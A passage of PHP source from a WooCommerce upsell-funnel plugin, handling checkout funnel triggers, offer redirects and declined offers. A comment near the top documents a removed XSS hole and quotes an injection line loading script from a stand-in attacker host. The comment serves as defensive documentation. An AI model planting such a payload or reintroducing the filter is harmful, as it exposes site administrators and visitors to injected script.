		$upsell_no_shortcode  = array( 'http://[wps_upsell_no]', 'https://[wps_upsell_no]' );

		$content = str_replace( $upsell_yes_shortcode, '[wps_upsell_yes]', $content );
		$content = str_replace( $upsell_no_shortcode, '[wps_upsell_no]', $content );

		return $content;
	}

	/**
	 * REMOVED: wocuf_lite_allow_script_tags() function has been removed entirely.
	 *
	 * Security Fix: The wp_kses_allowed_html filter that this function was hooked to has been removed.
	 * The plugin uses wp_add_inline_script() for custom JavaScript (see post_global_custom_js method),
	 * which is the secure WordPress-recommended way to add scripts. The previous wp_kses_allowed_html
	 * filter was creating a site-wide XSS vulnerability because:
	 *
	 * 1. It allowed <script> tags in the 'post' context site-wide
	 * 2. The 'post' context is used by wp_kses_post(), content_save_pre, and excerpt_save_pre
	 * 3. WordPress routes content from Contributors and Authors (users without unfiltered_html capability)
	 *    through these filters when they create/edit posts
	 * 4. This meant any Contributor or Author could inject <script src="//attacker.tld/x.js"></script>
	 *    into post content, which would execute for administrators reviewing the content and all site visitors
	 * 5. Comments were also affected, allowing unauthenticated attackers to inject scripts
	 *
	 * The fix: This function and its filter registration have been completely removed.
	 * The plugin's functionality is not affected because wp_add_inline_script() is already being used correctly.
	 */

	/**
	 * Initiate Upsell Orders before processing payment in case of checkout shortcode.
	 *
	 * @param int $order_id order id.
	 *
	 * @since 1.0.0
	 *
	 * @throws Exception Throws exception when error.
	 */
	public function wps_wocuf_initate_upsell_orders_shortcode_checkout_org( $order_id ) {
		$checkout_nonce = ! empty( $_POST['checkout_order_processed_nonce'] ) ? sanitize_text_field( wp_unslash( $_POST['checkout_order_processed_nonce'] ) ) : '';

		if ( isset( $_POST['checkout_order_processed_nonce'] ) && wp_verify_nonce( $checkout_nonce, 'checkout_order_processed_nonce' ) ) {
			if ( empty( $_GET['wc-ajax'] ) || 'checkout' !== $_GET['wc-ajax'] ) {
				return;
			}
		}
		$order = wc_get_order( $order_id );
		$this->wps_wocuf_initiate_upsell_orders( $order );
	}



	/**
	 * Initiate Upsell Orders before processing payment.
	 *
	 * @param object $order Order data.
	 * @since    1.0.0
	 * @throws Exception Throws exception when error.
	 */
	public function wps_wocuf_initiate_upsell_orders( $order ) {

		$order_id = $order->get_id();
		$payment_method = $order->get_payment_method();

		$supported_gateways = wps_upsell_lite_supported_gateways_funnel_builder();

		if ( in_array( $payment_method, $supported_gateways, true ) ) {

			// Smart Offer Recommendations: decide AI offer products for this order before funnels are read.
			Upsell_Order_Bump_Reco_Public::prepare_upsell_order( $order );

			$wps_wocuf_pro_all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

			$wps_wocuf_pro_flag = 0;

			$wps_wocuf_pro_proceed = false;

			if ( empty( $wps_wocuf_pro_all_funnels ) ) {

				return;
			} elseif ( empty( $order ) ) {

				return;
			}

			$funnel_redirect = false;

			if ( ! empty( $order ) ) {
				if ( function_exists( 'wcs_order_contains_subscription' ) && ( wcs_order_contains_subscription( $order_id ) || wcs_order_contains_renewal( $order_id ) ) ) {
					return;
				}

				$wps_wocuf_pro_placed_order_items = $order->get_items();

				$ocuf_ok = $order->get_order_key();

				$ocuf_ofd = 0;

				if ( is_array( $wps_wocuf_pro_all_funnels ) ) {

					// Move Global Funnels at the last of the array while maintaining it's key, so they execute at last.
					foreach ( $wps_wocuf_pro_all_funnels as $funnel_key => $single_funnel_array ) {

						$global_funnel = ! empty( $single_funnel_array['wps_wocuf_global_funnel'] ) ? $single_funnel_array['wps_wocuf_global_funnel'] : '';

						// Check if global funnel.
						if ( 'yes' === $global_funnel ) {

							// Unset.
							unset( $wps_wocuf_pro_all_funnels[ $funnel_key ] );

							// Append at last with the same key.
							$wps_wocuf_pro_all_funnels[ $funnel_key ] = $single_funnel_array;
						}
					}

					// Main Foreach for Triggering Upsell Offers.
					foreach ( $wps_wocuf_pro_all_funnels as $wps_wocuf_pro_single_funnel => $wps_wocuf_pro_funnel_data ) {

						$is_global_funnel = ! empty( $wps_wocuf_pro_funnel_data['wps_wocuf_global_funnel'] ) && 'yes' === $wps_wocuf_pro_funnel_data['wps_wocuf_global_funnel'] ? $wps_wocuf_pro_funnel_data['wps_wocuf_global_funnel'] : false;

						$wps_wocuf_pro_funnel_target_products = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_target_pro_ids'] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_target_pro_ids'] : array();
						$funnel_target_product_categories = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['target_categories_ids'] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['target_categories_ids'] : array();

						$wps_wocuf_pro_existing_offers = ! empty( $wps_wocuf_pro_funnel_data['wps_wocuf_applied_offer_number'] ) ? $wps_wocuf_pro_funnel_data['wps_wocuf_applied_offer_number'] : array();

						// Smart Offer Recommendations: targeting mode for this funnel.
						$wps_ubo_targeting_mode = Upsell_Order_Bump_Reco_Public::effective_mode( $wps_wocuf_pro_funnel_data );
						$wps_ubo_use_rules      = 'smart' !== $wps_ubo_targeting_mode;
						$wps_ubo_smart_match    = 'static' !== $wps_ubo_targeting_mode && Upsell_Order_Bump_Reco_Public::funnel_matches_order( $wps_wocuf_pro_single_funnel, $wps_wocuf_pro_funnel_data, $order );

						// To get the first offer from current funnel.
						if ( count( $wps_wocuf_pro_existing_offers ) ) {

							foreach ( $wps_wocuf_pro_existing_offers as $key => $value ) {

								$ocuf_ofd = $key;
								break;
							}
						}

						if ( is_array( $wps_wocuf_pro_placed_order_items ) && count( $wps_wocuf_pro_placed_order_items ) ) {
							foreach ( $wps_wocuf_pro_placed_order_items as $item_key => $wps_wocuf_pro_single_item ) {
								$wps_wocuf_pro_variation_id = $wps_wocuf_pro_single_item->get_variation_id();

								$wps_wocuf_pro_product_id = $wps_wocuf_pro_single_item->get_product_id();

								$product_categories = array();

								if ( ! empty( $funnel_target_product_categories ) ) {

									$product_cat_obj_array = get_the_terms( $wps_wocuf_pro_product_id, 'product_cat' );

									if ( ! empty( $product_cat_obj_array ) && is_array( $product_cat_obj_array ) && count( $product_cat_obj_array ) ) {

										foreach ( $product_cat_obj_array as $product_cat_obj ) {

											if ( ! empty( $product_cat_obj->term_id ) ) {

												$product_categories[] = $product_cat_obj->term_id;
											}
										}
									}
								}

								if ( ( $wps_ubo_use_rules && ( in_array( (string) $wps_wocuf_pro_product_id, $wps_wocuf_pro_funnel_target_products, true ) || ( ! empty( $wps_wocuf_pro_variation_id ) && in_array( (string) $wps_wocuf_pro_variation_id, $wps_wocuf_pro_funnel_target_products, true ) ) || ( ! empty( $product_categories ) && ! empty( array_intersect( $product_categories, $funnel_target_product_categories ) ) ) ) ) || ( $is_global_funnel ) || $wps_ubo_smart_match ) {

									// Check if funnel is saved after version 3.0.0.
									$funnel_saved_after_version_3 = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_fsav3'] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_fsav3'] : '';

									// For funnels saved after version 3.0.0.
									if ( 'true' === $funnel_saved_after_version_3 ) {

										// Check if funnel is live or not.
										$funnel_status = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_funnel_status'] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_funnel_status'] : '';

										// For Admin Funnel Will trigger for both Live and Sandbox statuses.

										if ( ! current_user_can( 'manage_options' ) ) {

											if ( 'yes' !== $funnel_status ) {

												// Break from placed order items loop and move to next funnel.
												break;
											}
										}
									}

									// Dynamic condition check to show the funnel.
									$wps_ubo_condition_show = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_ubo_condition_show'] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_ubo_condition_show'] : '';
									if ( 'yes' === $wps_ubo_condition_show ) {
										if ( ! wc_dynamic_discount_conditions_pass( 'wps_funnel_one', $wps_wocuf_pro_single_funnel ) ) {
											break;
										}
									}

									/**
									 * Check for funnel schedule.
									 * Since v3.0.0 convert data into array first.
									 */
									$wps_wocuf_pro_funnel_schedule = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_pro_funnel_schedule'] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_pro_funnel_schedule'] : array( '7' );

									if ( '0' === $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_pro_funnel_schedule'] ) {

										$wps_wocuf_pro_funnel_schedule = array( '0' );
									} elseif ( ! is_array( $wps_wocuf_pro_funnel_schedule ) ) {

										$wps_wocuf_pro_funnel_schedule = array( $wps_wocuf_pro_funnel_schedule );
									}

									// In order to use server time only.
									$current_schedule = gmdate( 'w' );

									if ( in_array( '7', $wps_wocuf_pro_funnel_schedule, true ) ) {

										$wps_wocuf_pro_proceed = true;
									} elseif ( in_array( (string) $current_schedule, $wps_wocuf_pro_funnel_schedule, true ) ) {

										$wps_wocuf_pro_proceed = true;
									}

									if ( false === $wps_wocuf_pro_proceed ) {

										// Break from placed order items loop and move to next funnel.
										break;
									}

									// Array of offers with product id.
									if ( ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] ) && is_array( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] ) ) {

										/**
										 * Set funnel as shown if is exclusive offer funnel.
										 * Do it just after checking target.
										 * Exclusive Offer
										 */
										if ( ! empty( $wps_wocuf_pro_funnel_data['wps_wocuf_exclusive_offer'] ) && 'yes' === $wps_wocuf_pro_funnel_data['wps_wocuf_exclusive_offer'] ) {

											// Check if funnel still exists.
											if ( ! empty( $wps_wocuf_pro_funnel_data ) ) {

												if ( ! empty( $wps_wocuf_pro_funnel_data['wps_wocuf_exclusive_offer'] ) && 'yes' === $wps_wocuf_pro_funnel_data['wps_wocuf_exclusive_offer'] ) {

													$offer_already_shown_to_users = ! empty( $wps_wocuf_pro_funnel_data['offer_already_shown_to_users'] ) ? $wps_wocuf_pro_funnel_data['offer_already_shown_to_users'] : array();

													$current_customer = ! empty( $order ) ? $order->get_billing_email() : '';

													if ( ! empty( $current_customer ) && ! empty( $offer_already_shown_to_users ) && in_array( $current_customer, $offer_already_shown_to_users, true ) ) {

														// Skip to next funnel.
														break;
													}

													// Not skipped. Mark as shown to this customer.
													array_push( $offer_already_shown_to_users, $current_customer );
													$wps_wocuf_pro_funnel_data['offer_already_shown_to_users'] = $offer_already_shown_to_users;

													$wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ] = $wps_wocuf_pro_funnel_data;

													// Sort Funnels before saving.
													$sorted_upsell_funnels = $wps_wocuf_pro_all_funnels;

													ksort( $sorted_upsell_funnels );

													update_option( 'wps_wocuf_funnels_list', $sorted_upsell_funnels );
												}
											}
										}

										/**
										 * Smart Offer Upgrade. ( Will not work for Global Funnel )
										 */
										if ( ! empty( $wps_wocuf_pro_funnel_data['wps_wocuf_smart_offer_upgrade'] ) && 'yes' === $wps_wocuf_pro_funnel_data['wps_wocuf_smart_offer_upgrade'] && ! $is_global_funnel ) {

											if ( ! empty( $item_key ) ) {

												wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '__smart_offer_upgrade_target_key', $item_key );
											}
										}

										// To skip funnel if any funnel offer product is already present during checkout ( Order Items ).
										$wps_upsell_global_settings = get_option( 'wps_upsell_lite_global_options', array() );

										$skip_similar_offer = ! empty( $wps_upsell_global_settings['skip_similar_offer'] ) ? $wps_upsell_global_settings['skip_similar_offer'] : 'yes';

										if ( 'yes' === $skip_similar_offer ) {

											$offer_product_in_cart = false;

											foreach ( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] as $product_in_funnel_id_array ) {

												if ( ! empty( $product_in_funnel_id_array ) ) {

													// In v2.0.0, it was array so handling accordingly.
													if ( is_array( $product_in_funnel_id_array ) && count( $product_in_funnel_id_array ) ) {

														foreach ( $product_in_funnel_id_array as $product_in_funnel_id ) {

															foreach ( $wps_wocuf_pro_placed_order_items as $item_key => $wps_wocuf_pro_single_item ) {

																/**
																 * Get get_product()->get_id() will return actual id, no need to call
																 * get_variation_id() separately.
																 */
																if ( (int) $wps_wocuf_pro_single_item->get_product()->get_id() === absint( $product_in_funnel_id ) ) {

																	$offer_product_in_cart = true;
																	break 3;
																}
															}
														}
													} else {

														foreach ( $wps_wocuf_pro_placed_order_items as $item_key => $wps_wocuf_pro_single_item ) {

															/**
															 * Get get_product()->get_id() will return actual id, no need to call
															 * get_variation_id() separately.
															 */
															if ( (int) $wps_wocuf_pro_single_item->get_product()->get_id() === absint( $product_in_funnel_id_array ) ) {

																$offer_product_in_cart = true;
																break 2;
															}
														}
													}
												}
											}

											if ( true === $offer_product_in_cart ) {

												break;
											}
										}

										/**
										 * Smart Skip if already purchased.
										 * since v3.0.0
										 */
										$smart_skip_if_purchased = ! empty( $wps_upsell_global_settings['smart_skip_if_purchased'] ) ? $wps_upsell_global_settings['smart_skip_if_purchased'] : '';

										if ( is_user_logged_in() && 'yes' === $smart_skip_if_purchased ) {

											$offer_product_already_purchased = false;

											if ( ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] ) && is_array( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] ) ) {

												foreach ( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] as $single_offer_id ) {

													if ( true === self::wps_wocuf_skip_for_pre_order( $single_offer_id ) ) {

														// If already purchased.
														$offer_product_already_purchased = true;
														break;
													}
												}
											}

											if ( true === $offer_product_already_purchased ) {

												break;
											}
										}

										// To skip funnel if any offer product in funnel is out of stock.

										$product_in_funnel_stock_out = false;
										foreach ( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'] as $product_in_funnel_id_array ) {

											if ( ! empty( $product_in_funnel_id_array ) ) {

												// In v2.0.0, it was array so handling accordingly.
												if ( is_array( $product_in_funnel_id_array ) && count( $product_in_funnel_id_array ) ) {

													foreach ( $product_in_funnel_id_array as $product_in_funnel_id ) {

														$product_in_funnel = wc_get_product( $product_in_funnel_id );

														if ( ! $this->is_offer_product_available( $product_in_funnel_id ) || ! $product_in_funnel->is_in_stock() ) {

															$product_in_funnel_stock_out = true;
															break 2;
														}
													}
												} else {

													$product_in_funnel = wc_get_product( $product_in_funnel_id_array );

													if ( ! $this->is_offer_product_available( $product_in_funnel_id_array ) || ! $product_in_funnel->is_in_stock() ) {

														$product_in_funnel_stock_out = true;
														break;
													}
												}
											}
										}

										if ( true === $product_in_funnel_stock_out ) {

											break;
										}
									}

									// $ocuf_ofd is first offer id in funnel, check if product id is set in it.
									if ( ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_products_in_offer'][ $ocuf_ofd ] ) ) {

										$funnel_offer_post_id_assigned = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_post_id_assigned'][ $ocuf_ofd ] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_post_id_assigned'][ $ocuf_ofd ] : '';
										wps_wocfo_hpos_delete_meta_data_funnel_builder( $funnel_offer_post_id_assigned, '_elementor_element_cache' );

										// When funnel is saved since v3.0.0 and offer post id is assigned and elementor active.
										if ( ( ! empty( $funnel_offer_post_id_assigned ) && 'true' === $funnel_saved_after_version_3 && wps_upsell_lite_elementor_plugin_active_funnel_builder() ) || wps_upsell_divi_builder_plugin_active_funnel_builder() ) {

											$redirect_to_upsell = false;

											$offer_template = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_pro_offer_template'][ $ocuf_ofd ] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_pro_offer_template'][ $ocuf_ofd ] : '';

											// When template is set to custom.
											if ( 'custom' === $offer_template ) {

												$custom_offer_page_url = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_offer_custom_page_url'][ $ocuf_ofd ] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_offer_custom_page_url'][ $ocuf_ofd ] : '';

												if ( ! empty( $custom_offer_page_url ) ) {

													$redirect_to_upsell = true;
													$redirect_to_url    = $custom_offer_page_url;
												}
											} elseif ( ! empty( $offer_template ) ) {

												// When template is set to one, two or three.
												$offer_assigned_post_id = ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_post_id_assigned'][ $ocuf_ofd ] ) ? $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_upsell_post_id_assigned'][ $ocuf_ofd ] : '';
												if ( ! empty( $offer_assigned_post_id ) && 'publish' === get_post_status( $offer_assigned_post_id ) ) {

													$redirect_to_upsell = true;
													$redirect_to_url    = get_page_link( $offer_assigned_post_id );
												}
											}

											if ( true === $redirect_to_upsell ) {

												$funnel_redirect = true;

												$wps_wocuf_pro_nonce = wp_create_nonce( 'funnel_offers' );

												$result = add_query_arg(
													array(
														'ocuf_ns' => $wps_wocuf_pro_nonce,
														'ocuf_fid' => $wps_wocuf_pro_single_funnel,
														'ocuf_ok' => $ocuf_ok,
														'ocuf_ofd' => $ocuf_ofd,
													),
													$redirect_to_url
												);

												$wps_wocuf_pro_flag = 1;

												// Break from placed order items loop with both funnel redirect and pro flag as true.
												break;
											}
										} else { // When funnel is saved before v3.0.0.
											$wps_wocuf_pro_offer_page_id = get_option( 'wps_wocuf_pro_funnel_default_offer_page', '' );

											if ( isset( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_offer_custom_page_url'][ $ocuf_ofd ] ) && ! empty( $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_offer_custom_page_url'][ $ocuf_ofd ] ) ) {
												$redirect_to_url = $wps_wocuf_pro_all_funnels[ $wps_wocuf_pro_single_funnel ]['wps_wocuf_offer_custom_page_url'][ $ocuf_ofd ];
											} elseif ( ! empty( $wps_wocuf_pro_offer_page_id ) && 'publish' === get_post_status( $wps_wocuf_pro_offer_page_id ) ) {
												$redirect_to_url = get_page_link( $wps_wocuf_pro_offer_page_id );
											} else {

												// Break from placed order items loop and move to next funnel.
												break;
											}

											$funnel_redirect = true;

											$wps_wocuf_pro_nonce = wp_create_nonce( 'funnel_offers' );

											$result = add_query_arg(
												array(
													'ocuf_ns' => $wps_wocuf_pro_nonce,
													'ocuf_fid' => $wps_wocuf_pro_single_funnel,
													'ocuf_ok' => $ocuf_ok,
													'ocuf_ofd' => $ocuf_ofd,
												),
												$redirect_to_url
											);

											$wps_wocuf_pro_flag = 1;

											// Break from placed order items loop with both funnel redirect and pro flag as true.
											break;
										}
									}
								}
							}
						}

						if ( 1 === $wps_wocuf_pro_flag ) {

							// Break from 'all funnels' loop.
							break;
						}
					}
				}

				if ( $funnel_redirect ) {

					$available_gateways = WC()->payment_gateways->get_available_payment_gateways();

					if ( 'stripe_cc' === $payment_method ) {

						$checkout_nonce = ! empty( $_POST['checkout_order_processed_nonce'] ) ? sanitize_text_field( wp_unslash( $_POST['checkout_order_processed_nonce'] ) ) : '';

						if ( isset( $_POST['checkout_order_processed_nonce'] ) && wp_verify_nonce( $checkout_nonce, 'checkout_order_processed_nonce' ) ) {
							if ( empty( $_GET['wc-ajax'] ) || 'checkout' !== $_GET['wc-ajax'] ) {
								return;
							}
						}
						wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_post_data', $_POST );

						if ( empty( $available_gateways[ $payment_method ] ) ) {

							wc_clear_notices();
							throw new Exception( esc_html__( 'Error processing checkout. Please try again with another payment method.', 'upsell-order-bump-offer-for-woocommerce' ) );
						} else {

							// Process Subscriptions for pre upsell products from Order.
							if ( wps_upsell_org_order_contains_subscription_funnel_builder( $order_id ) && wps_upsell_org_pg_supports_subs_funnel_builder( $order_id ) ) {

								wps_upsell_org_create_subscriptions_for_order_funnel_builder( $order_id, $order );
							}

							/**
							 * Process WPS Subscriptions for pre upsell products from Order.
							 */
							if ( class_exists( 'Subscriptions_For_Woocommerce_Compatiblity' ) && true === Subscriptions_For_Woocommerce_Compatiblity::pg_supports_subs( $order_id ) && true === Subscriptions_For_Woocommerce_Compatiblity::order_contains_subscription( $order_id ) ) {

								$compat_class = new Subscriptions_For_Woocommerce_Compatiblity( 'Subscriptions_For_Woocommerce_Compatiblity', '1.0.0' );
								$compat_class->create_subscriptions_for_order( $order_id, $_POST );
							}

							$is_block_checkout = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_wocfo_org_checkout_through_block', true );

							if ( 'block_checkout' == $is_block_checkout ) {

								$this->initial_redirection_to_upsell_offer_and_triggers( $order_id, $wps_wocuf_pro_single_funnel, $result );
								return;
							} else {

								$this->initial_redirection_to_upsell_offer_and_triggers( $order_id, $wps_wocuf_pro_single_funnel, $result );
								return;
							}
						}
					} else {
						// For cron - Upsell is initialized. As just going to Redirect.
						wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, 'wps_ocufp_upsell_initialized', time() );

						$this->initial_redirection_to_upsell_offer_and_triggers( $order_id, $wps_wocuf_pro_single_funnel, $result );
					}
				} else {

					return;
				}
			}

			return;
		}
	}



	/**
	 * Skip offer product in case of the purchased in prevous orders.
	 *
	 * @param      string $offer_product_id    The Offer product id to check.
	 *
	 * @since    3.0.0
	 */
	public static function wps_wocuf_skip_for_pre_order( $offer_product_id = '' ) {

		if ( empty( $offer_product_id ) ) {

			return;
		}

		$offer_product = wc_get_product( $offer_product_id );

		// In case the offer is variable parent then no need to check this.
		if ( ! empty( $offer_product ) && is_object( $offer_product ) && $offer_product->has_child() ) {

			return false;
		}

		// Current user ID.
		$customer_user_id = get_current_user_id();

		// Getting current customer orders.
		$order_statuses = array( 'wc-on-hold', 'wc-processing', 'wc-completed' );

		$customer_user_id = get_current_user_id();
		$customer_orders = wc_get_orders(
			array(
				'customer' => $customer_user_id,
				'order' => 'DESC',
				'status' => array( 'wc-on-hold', 'wc-processing', 'wc-completed' ),
				'return'   => 'ids',
				'numberposts' => -1,
			)
		);

		// Past Orders.
		foreach ( $customer_orders as $key => $single_order_id ) {

			// Continue if order is not a valid one.
			if ( ! $single_order_id ) {

				continue;
			}

			$single_order = wc_get_order( $single_order_id );

			// Continue if Order object is not a valid one.
			if ( empty( $single_order ) || ! is_object( $single_order ) || is_wp_error( $single_order ) ) {

				continue;
			}

			$items_purchased = $single_order->get_items();

			foreach ( $items_purchased as $key => $single_item ) {

				$product_id = ! empty( $single_item['variation_id'] ) ? $single_item['variation_id'] : $single_item['product_id'];

				if ( (int) $product_id === (int) $offer_product_id ) {

					return true;
				}
			}
		}

		return false;
	}


	/**
	 * Initial redirection to Upsell offers
	 * and important Triggers.
	 *
	 * @param int   $order_id order id.
	 * @param mixed $funnel_id funnel id.
	 * @param mixed $upsell_offer_link upsell offer link.
	 * @param mixed $safe_redirect safe redirect.
	 *
	 * @since    3.0.0
	 */
	public function initial_redirection_to_upsell_offer_and_triggers( $order_id, $funnel_id, $upsell_offer_link, $safe_redirect = false ) {

		/**
		 * As just going to redirect, means upsell is initialized for this order.
		 *
		 * This can be used to track upsell orders in which browser window was closed
		 * and other purposes.
		 */
		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, 'wps_upsell_order_started', 'true' );
		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, 'wps_funnel_id_for_crm_data', $funnel_id );

		// Add Upsell Funnel Id to order meta for Sales by Funnel tracking.
		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, 'wps_upsell_funnel_id', $funnel_id );

		// Add Funnel Triggered count and Offer View Count for the current Funnel.
		$sales_by_funnel = new WPS_Upsell_Report_Sales_By_Funnel_Bump( $funnel_id );
		$sales_by_funnel->add_funnel_triggered_count();
		$sales_by_funnel->add_offer_view_count();

		// Store Order ID in session so it can be re-used after payment failure.
		WC()->session->set( 'order_awaiting_payment', $order_id );

		$upsell_result = array(
			'result'   => 'success',
			'redirect' => $upsell_offer_link,
		);

		$is_block_checkout = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_wocfo_org_checkout_through_block', true );

		if ( 'block_checkout' == $is_block_checkout ) {
			wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, 'wps_wocfo_upsell_funnel_redirection_link_org', $upsell_offer_link );
		} else {
			// Redirect to upsell offer page.
			if ( ! is_ajax() ) {
				wp_redirect($upsell_result['redirect']); //phpcs:ignore
				exit;
			}

			wp_send_json( $upsell_result );
		}
	}


	/**
	 * Initiate Upsell Orders before processing payment in case of checkout block.
	 *
	 * @param object $order is the current order object.
	 *
	 * @since 1.0.0
	 *
	 * @throws Exception Throws exception when error.
	 */
	public function wps_wocuf_initate_upsell_orders_api_checkout_org( $order ) {
		$order_id = $order->get_id();
		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_wocfo_org_checkout_through_block', 'block_checkout' );

		$this->wps_wocuf_initiate_upsell_orders( $order );
	}

	/**
	 * Validate if current offer is already processed on Upsell Action.
	 *
	 * @param mixed $order_id order id.
	 * @param mixed $current_offer_id current offer id.
	 * @since    3.0.1
	 */
	public function validate_offers_processed_on_upsell_action( $order_id, $current_offer_id ) {

		if ( empty( $order_id ) || empty( $current_offer_id ) ) {

			return;
		}

		$offers_processed = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_offers_processed', true );

		if ( ! empty( $offers_processed ) && is_array( $offers_processed ) ) {

			foreach ( $offers_processed as $offer_id => $url ) {

				// When offer is already processed, redirect to previous result of action that was taken.
				if ( (int) $current_offer_id === (int) $offer_id ) {

					wp_redirect($url); //phpcs:ignore
					exit;
				}
			}
		}
	}


	/**
	 * Initiate Order Payment and redirect.
	 *
	 * @since    1.0.0
	 * @param    int $order_id    Order ID.
	 */
	public function initiate_order_payment_and_redirect( $order_id ) {

		$order = new WC_Order( $order_id );

		if ( empty( $order ) ) {

			return false;
		}

		// As Order Payment is initiated so Expire further Offers.
		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_expire_further_offers', true );

		// Delete Offers Processed data as now we don't need it.
		wps_wocfo_hpos_delete_meta_data_funnel_builder( $order_id, '_wps_upsell_offers_processed' );

		$result = $this->upsell_order_final_payment( $order_id );

		$is_block_checkout = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_wocfo_org_checkout_through_block', true );

		if ( 'block_checkout' == $is_block_checkout ) {

			$url    = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, 'wps_wocuf_upsell_funnel_order_redirection_link', true );

			if ( isset( $result['result'] ) && 'success' === $result['result'] ) {

				wp_redirect($result['redirect']); //phpcs:ignore
				exit;
			}
		}

		$url = $order->get_checkout_order_received_url();

		if ( isset( $result['result'] ) && 'success' === $result['result'] ) {

			wp_redirect($result['redirect']); //phpcs:ignore
			exit;
		}

		if ( isset( $result['result'] ) && 'failure' === $result['result'] ) {

			global $woocommerce;
			$cart_page_url = function_exists( 'wc_get_cart_url' ) ? wc_get_cart_url() : $woocommerce->cart->get_cart_url();

			wp_redirect($cart_page_url); //phpcs:ignore
			exit;
		} else {

			wp_redirect($url); //phpcs:ignore
			exit;
		}
	}


	/**
	 * When user clicks on No thanks for Upsell offer.
	 *
	 * @since    1.0.0
	 */
	public function wps_wocuf_pro_process_the_funnel() {
		if ( isset( $_GET['ocuf_th'] ) && 1 === (int) $_GET['ocuf_th'] && isset( $_GET['ocuf_ofd'] ) && isset( $_GET['ocuf_fid'] ) && isset( $_GET['ocuf_ok'] ) && isset( $_GET['ocuf_ns'] ) ) {

			$offer_id = sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) );

			$funnel_id = sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) );

			$order_key = sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) );

			$wp_nonce = sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) );

			$order_id = wc_get_order_id_by_order_key( $order_key );

			// The same offer cannot be accepted and declined at the same time.
			$offer_claim = $this->claim_order_for_offer( $order_id );

			if ( ! $this->is_valid_live_offer_request( $order_id, $funnel_id, $offer_id, $wp_nonce ) ) {
				$this->expire_offer();
			}

			$this->maybe_finish_waiting_request( $offer_claim, $order_id );

			if ( ! empty( $order_id ) ) {

				$order = wc_get_order( $order_id );

				$already_processed_order_statuses = array(
					'failed',
				);

				// If order or payment is already processed.
				if ( in_array( $order->get_status(), $already_processed_order_statuses, true ) || $this->expire_further_offers( $order_id ) ) {

					$this->expire_offer();
				}

				// Check for offers processed.
				$current_offer_id = $offer_id;
				$this->validate_offers_processed_on_upsell_action( $order_id, $current_offer_id );
			}

			// Add Offer Reject Count for the current Funnel.
			$sales_by_funnel = new WPS_Upsell_Report_Sales_By_Funnel_Bump( $funnel_id );
			$sales_by_funnel->add_offer_reject_count();

			$wps_wocuf_pro_all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

